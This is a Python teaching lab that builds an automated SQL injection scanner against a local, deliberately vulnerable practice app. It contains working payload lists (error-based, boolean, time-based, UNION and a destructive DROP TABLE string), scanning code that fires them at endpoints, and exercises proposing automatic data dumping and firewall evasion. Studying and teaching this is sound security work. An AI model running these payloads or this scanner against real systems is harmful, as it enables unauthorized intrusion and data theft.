#!/usr/bin/env python3
"""
============================================================================
MODULE 4, LAB 11: Automated SQL Injection Scanner
============================================================================

🎯 OBJECTIVE: Build your OWN SQL injection scanner from scratch.
              This teaches you how tools like sqlmap work internally.

💡 WHY BUILD YOUR OWN SCANNER?
   - Understand how automated tools detect vulnerabilities
   - Customize detection for unusual/complex injection points
   - Improve your manual testing skills
   - Impress interviewers with tool-building ability

📝 HOW TO RUN:
   1. Start the vulnerable app first
   2. python3 11_automated_sqli_scanner.py

============================================================================
"""

import requests
import re
import sys
import time
from urllib.parse import urljoin, urlparse, parse_qs

# ============================================================================
# CONFIGURATION
# ============================================================================

BASE_URL = "http://127.0.0.1:5000"

# ============================================================================
# SQL INJECTION DETECTION PAYLOADS
# ============================================================================
# These payloads are designed to DETECT if a parameter is vulnerable.
# Each payload tries to trigger a specific behavior.
#
# 🔍 PENTEST NOTE: A good scanner uses multiple detection methods:
#    1. Error-based: Does the payload cause a SQL error?
#    2. Boolean-based: Does the page change based on TRUE/FALSE conditions?
#    3. Time-based: Does the response take longer with a SLEEP payload?
#    4. UNION-based: Can we append our own query?
# ============================================================================

# Error-based payloads — these should cause SQL syntax errors
ERROR_PAYLOADS = [
    "'",                          # Single quote — breaks string literals
    "\"",                         # Double quote
    "' OR '",                     # Unclosed OR condition
    "1' AND '1'='2",             # Logical test
    "1 OR 1=1",                   # Always-true condition
    "'; DROP TABLE test; --",     # Classic destructive payload
    "' UNION SELECT NULL --",     # UNION attempt
]

# SQL error signatures — strings that indicate a SQL error occurred
# 🔍 PENTEST NOTE: Different databases have different error messages.
#    Recognizing the database type from errors is called "fingerprinting."
SQL_ERROR_SIGNATURES = [
    # SQLite errors
    "unrecognized token",
    "near \"",
    "SQL logic error",
    "no such table",
    "no such column",
    "SELECTs to the left and right of UNION",
    
    # MySQL errors
    "You have an error in your SQL syntax",
    "MySQL",
    "MariaDB",
    
    # PostgreSQL errors
    "ERROR:  syntax error",
    "unterminated quoted string",
    "pg_",
    
    # MSSQL errors
    "Unclosed quotation mark",
    "Microsoft OLE DB",
    "ODBC SQL Server",
    
    # Generic indicators
    "SQL",
    "syntax",
    "query",
    "database error",
    "ORA-",  # Oracle
]

# Boolean-based payloads — pairs of TRUE and FALSE conditions
BOOLEAN_PAYLOADS = [
    ("' OR '1'='1' --", "' OR '1'='2' --"),   # True vs False
    ("' OR 1=1 --",      "' OR 1=2 --"),        # Numeric comparison
    ("1 OR 1=1",         "1 OR 1=2"),            # Without quotes
]

# Time-based payloads (for blind injection)
# 🔍 PENTEST NOTE: These work when there's NO visible output.
# We make the database SLEEP and measure the response time.
TIME_PAYLOADS = {
    "sqlite": "' OR 1=1; SELECT CASE WHEN (1=1) THEN RANDOMBLOB(100000000) ELSE 0 END --",
    "mysql":  "' OR SLEEP(3) --",
    "pgsql":  "' OR pg_sleep(3) --",
    "mssql":  "' WAITFOR DELAY '0:0:3' --",
}


class SQLiScanner:
    """
    A basic SQL injection vulnerability scanner.
    
    This scanner tests URL parameters for SQL injection vulnerabilities
    using multiple detection techniques.
    
    🔍 PENTEST NOTE: Real scanners like sqlmap are much more sophisticated,
       but they use these same fundamental techniques.
    """
    
    def __init__(self, base_url):
        # Session maintains cookies between requests (like a browser)
        self.session = requests.Session()
        self.base_url = base_url
        self.findings = []  # Store our vulnerability findings
    
    def authenticate(self, username, password):
        """Log in to the application to test authenticated endpoints."""
        print(f"[*] Authenticating as {username}...")
        response = self.session.post(
            f"{self.base_url}/login",
            data={"username": username, "password": password},
            allow_redirects=True
        )
        if "Welcome" in response.text or "Dashboard" in response.text:
            print("[+] Authentication successful!")
            return True
        print("[-] Authentication failed!")
        return False
    
    def scan_url(self, url, params):
        """
        Scan a single URL with parameters for SQL injection.
        
        Args:
            url: The endpoint URL (e.g., "/search")
            params: Dict of parameter names and sample values
                    e.g., {"q": "test"}
        """
        print(f"\n{'=' * 60}")
        print(f"  Scanning: {url}")
        print(f"  Parameters: {params}")
        print(f"{'=' * 60}")
        
        full_url = urljoin(self.base_url, url)
        
        for param_name, original_value in params.items():
            print(f"\n  [*] Testing parameter: {param_name}")
            
            # ---- Test 1: Error-Based Detection ----
            self._test_error_based(full_url, params, param_name)
            
            # ---- Test 2: Boolean-Based Detection ----
            self._test_boolean_based(full_url, params, param_name)
            
            # ---- Test 3: UNION-Based Detection ----
            self._test_union_based(full_url, params, param_name)
    
    def _test_error_based(self, url, params, target_param):
        """
        Test for error-based SQL injection.
        
        🔍 HOW IT WORKS:
           Send payloads that should cause SQL syntax errors.
           If the response contains SQL error messages, the parameter
           is likely vulnerable.
        """
        print(f"\n      --- Error-Based Detection ---")
        
        for payload in ERROR_PAYLOADS:
            # Create a copy of params with our payload injected
            test_params = params.copy()
            test_params[target_param] = payload
            
            try:
                response = self.session.get(url, params=test_params, timeout=10)
                response_text = response.text.lower()
                
                # Check if any SQL error signature appears in the response
                for signature in SQL_ERROR_SIGNATURES:
                    if signature.lower() in response_text:
                        finding = {
                            "type": "Error-Based SQLi",
                            "url": url,
                            "parameter": target_param,
                            "payload": payload,
                            "evidence": signature,
                            "severity": "HIGH"
                        }
                        self.findings.append(finding)
                        print(f"      [+] 🔴 VULNERABLE! Payload: {payload}")
                        print(f"          Evidence: Found '{signature}' in response")
                        return  # Found it — no need to test more payloads
                        
            except requests.RequestException as e:
                print(f"      [!] Request failed: {e}")
        
        print(f"      [-] No error-based SQLi detected")
    
    def _test_boolean_based(self, url, params, target_param):
        """
        Test for boolean-based blind SQL injection.
        
        🔍 HOW IT WORKS:
           Send two payloads: one that evaluates to TRUE and one to FALSE.
           If the responses are DIFFERENT, the SQL condition is being evaluated,
           meaning the parameter is injectable.
           
           Example:
             TRUE payload:  ' OR '1'='1' --  → returns all results
             FALSE payload: ' OR '1'='2' --  → returns no results
             If the page content differs → VULNERABLE
        """
        print(f"\n      --- Boolean-Based Detection ---")
        
        for true_payload, false_payload in BOOLEAN_PAYLOADS:
            test_params_true = params.copy()
            test_params_true[target_param] = true_payload
            
            test_params_false = params.copy()
            test_params_false[target_param] = false_payload
            
            try:
                response_true  = self.session.get(url, params=test_params_true, timeout=10)
                response_false = self.session.get(url, params=test_params_false, timeout=10)
                
                # Compare response lengths
                len_diff = abs(len(response_true.text) - len(response_false.text))
                
                # If there's a significant difference, the SQL is being evaluated
                # 🔍 PENTEST NOTE: A threshold of 50+ chars usually indicates
                #    different content being returned.
                if len_diff > 50:
                    finding = {
                        "type": "Boolean-Based Blind SQLi",
                        "url": url,
                        "parameter": target_param,
                        "payload": f"TRUE: {true_payload} / FALSE: {false_payload}",
                        "evidence": f"Response length diff: {len_diff} bytes",
                        "severity": "HIGH"
                    }
                    self.findings.append(finding)
                    print(f"      [+] 🔴 VULNERABLE!")
                    print(f"          TRUE payload response:  {len(response_true.text)} bytes")
                    print(f"          FALSE payload response: {len(response_false.text)} bytes")
                    print(f"          Difference: {len_diff} bytes")
                    return
                    
            except requests.RequestException as e:
                print(f"      [!] Request failed: {e}")
        
        print(f"      [-] No boolean-based SQLi detected")
    
    def _test_union_based(self, url, params, target_param):
        """
        Test for UNION-based SQL injection and determine column count.
        
        🔍 HOW IT WORKS:
           1. Use ORDER BY to find the number of columns
           2. Use UNION SELECT to verify injectable columns
        """
        print(f"\n      --- UNION-Based Detection ---")
        
        # Step 1: Find column count using ORDER BY
        column_count = 0
        for i in range(1, 20):
            test_params = params.copy()
            test_params[target_param] = f"' ORDER BY {i} --"
            
            try:
                response = self.session.get(url, params=test_params, timeout=10)
                if any(sig.lower() in response.text.lower() for sig in SQL_ERROR_SIGNATURES):
                    column_count = i - 1
                    break
            except requests.RequestException:
                break
        
        if column_count == 0:
            print(f"      [-] Could not determine column count")
            return
        
        print(f"      [+] Detected {column_count} columns")
        
        # Step 2: Verify with UNION SELECT
        null_cols = ", ".join(["NULL"] * column_count)
        test_params = params.copy()
        test_params[target_param] = f"' UNION SELECT {null_cols} --"
        
        try:
            response = self.session.get(url, params=test_params, timeout=10)
            if not any(sig.lower() in response.text.lower() for sig in SQL_ERROR_SIGNATURES):
                finding = {
                    "type": "UNION-Based SQLi",
                    "url": url,
                    "parameter": target_param,
                    "payload": f"' UNION SELECT {null_cols} --",
                    "evidence": f"{column_count} columns confirmed",
                    "severity": "CRITICAL"
                }
                self.findings.append(finding)
                print(f"      [+] 🔴 UNION injection CONFIRMED!")
                print(f"          {column_count} columns available for data extraction")
            else:
                print(f"      [-] UNION SELECT failed despite correct column count")
        except requests.RequestException as e:
            print(f"      [!] Request failed: {e}")
    
    def generate_report(self):
        """Generate a summary report of all findings."""
        
        print("\n" + "=" * 60)
        print("  📋 SCAN REPORT")
        print("=" * 60)
        
        if not self.findings:
            print("\n  No SQL injection vulnerabilities detected.")
            return
        
        print(f"\n  Total findings: {len(self.findings)}")
        
        # Count by severity
        severities = {}
        for f in self.findings:
            sev = f["severity"]
            severities[sev] = severities.get(sev, 0) + 1
        
        print(f"\n  By Severity:")
        for sev, count in sorted(severities.items()):
            icon = "🔴" if sev == "CRITICAL" else "🟠" if sev == "HIGH" else "🟡"
            print(f"    {icon} {sev}: {count}")
        
        print(f"\n  Detailed Findings:")
        for i, f in enumerate(self.findings, 1):
            print(f"\n  [{i}] {f['type']} — {f['severity']}")
            print(f"      URL:       {f['url']}")
            print(f"      Parameter: {f['parameter']}")
            print(f"      Payload:   {f['payload']}")
            print(f"      Evidence:  {f['evidence']}")
        
        print()


# ============================================================================
# MAIN
# ============================================================================

def main():
    print("""
╔══════════════════════════════════════════════════════╗
║        🔍 Automated SQL Injection Scanner            ║
║        Built from scratch for learning               ║
╚══════════════════════════════════════════════════════╝
    """)
    
    # Check if target is reachable
    try:
        requests.get(f"{BASE_URL}/login", timeout=3)
    except requests.ConnectionError:
        print("[-] Cannot reach the vulnerable app!")
        print("    Start it first with: python3 08_vulnerable_app.py")
        sys.exit(1)
    
    # Initialize the scanner
    scanner = SQLiScanner(BASE_URL)
    
    # Authenticate first (many endpoints require login)
    scanner.authenticate("john", "password123")
    
    # Define targets to scan
    # Each entry is: (url, {parameter: sample_value})
    targets = [
        ("/search",  {"q": "laptop"}),         # Product search
        ("/profile", {"id": "2"}),              # User profile
        ("/api/users", {"sort": "username"}),   # API endpoint
    ]
    
    # Scan each target
    for url, params in targets:
        scanner.scan_url(url, params)
    
    # Generate the final report
    scanner.generate_report()
    
    print("=" * 60)
    print("  ✅ Scan Complete!")
    print("=" * 60)


if __name__ == "__main__":
    main()


# ============================================================================
# 📝 EXERCISES FOR STUDENTS:
# ============================================================================
#
# 1. Add TIME-BASED detection to the scanner. Send a payload that makes
#    the database sleep, and measure if the response takes longer.
#
# 2. Add an AUTO-EXPLOIT feature: when UNION SQLi is detected,
#    automatically extract all table names and their data.
#
# 3. Add support for POST parameters (the login form).
#    Modify scan_url to accept a 'method' parameter.
#
# 4. Add a CRAWLING feature that automatically discovers URLs and
#    parameters by following links on the pages.
#
# 5. CHALLENGE: Add a WAF (Web Application Firewall) evasion module
#    that tries alternative encodings (URL encoding, double encoding,
#    case variations) when basic payloads are blocked.
# ============================================================================
